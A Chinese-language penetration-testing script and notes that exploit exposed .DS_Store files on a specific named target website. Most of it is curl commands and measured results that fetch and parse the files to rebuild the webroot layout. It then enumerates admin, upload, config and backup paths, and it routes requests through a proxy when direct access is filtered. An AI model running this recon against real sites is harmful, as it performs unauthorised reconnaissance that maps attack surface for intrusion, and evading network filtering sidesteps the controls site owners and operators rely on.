# .DS_Store 泄露 webroot 目录结构（可复现版）

metric: 只看 application/octet-stream + 魔数 Bud1 的 200/6148 响应；text/html 的 200 一律先当回落壳。

TARGET=https://1113fz653.y3876er0.top
# 本机直连被过滤时必须走 HTTP 代理出口；服务端固定 fetch.sh：
#   bash /opt/artex/data/tasks/6/i400/fetch.sh /.DS_Store

## 0) 基线（先做，否则后面全不可信）
curl -s -o /dev/null -w 'php404   %{http_code} %{content_type} %{size_download}\n' "$TARGET/zzqq1759999999.php"
# → 404 1673  (自定义 404 页, ETag "6a3bed3a-689")
curl -s -o /dev/null -w 'fallback %{http_code} %{content_type} %{size_download}\n' "$TARGET/zzqq1759999999"
# → 200 19741 (try_files 回落 index.html，与任何真实文件体积都不同)

## 1) 三处 .DS_Store
for p in /.DS_Store /static/.DS_Store /templates/.DS_Store; do
  echo "== $p"
  curl -s -o d.bin -D h.txt -w '%{http_code} %{content_type} %{size_download}\n' "$TARGET$p"
  grep -iE '^(HTTP/|content-type|content-length)' h.txt
  head -c 8 d.bin | xxd -p     # 期望 0000000142756431 = \x00\x00\x00\x01Bud1
  md5sum d.bin
done
# 实测：
#   /.DS_Store            200 application/octet-stream 6148  md5 7718c3841a5a4e8f43b9ed9fef8340b3
#   /static/.DS_Store     200 application/octet-stream 6148  md5 d8b9bf1fedfeded1aeb8c6c54e8c8413
#   /templates/.DS_Store  200 application/octet-stream 6148  md5 194577a7e20bdcc7afbb718f502c134c
# 三处 md5 不同 → 不是同一文件被 rewrite 回放

## 2) 解析（文件名在 UTF-16BE 区）
python3 - <<'EOF'
import re
d=open('d.bin','rb').read()
print(d[:8])                                   # b'\x00\x00\x00\x01Bud1'
print([s.decode('utf-16-be') for s in re.findall(rb'(?:[\x20-\x7e]\x00){2,}', d)])
EOF
# 根 .DS_Store  → ['static', 'templates']
# static/.DS_Store → ['mb8']   ⇒ 目录实为 /static/mb8/（模板目录）
# 由此还原：webroot 含 static/(mb8/)、templates/

## 3) 跟进（拿结构换攻击面）
# 目录存在性只认两类信号：裸目录 301、*.php 的 404；200 一律回落
for d in admin manage upload config data runtime bak; do
  printf '%-10s ' "$d"; curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "$TARGET/$d"
done
# 继续沿解出的目录打下一层：/static/.DS_Store 已知存在 ⇒ /static/mb8/.DS_Store 再解一层
curl -s -o d2.bin -w '%{http_code} %{size_download}\n' "$TARGET/static/mb8/.DS_Store"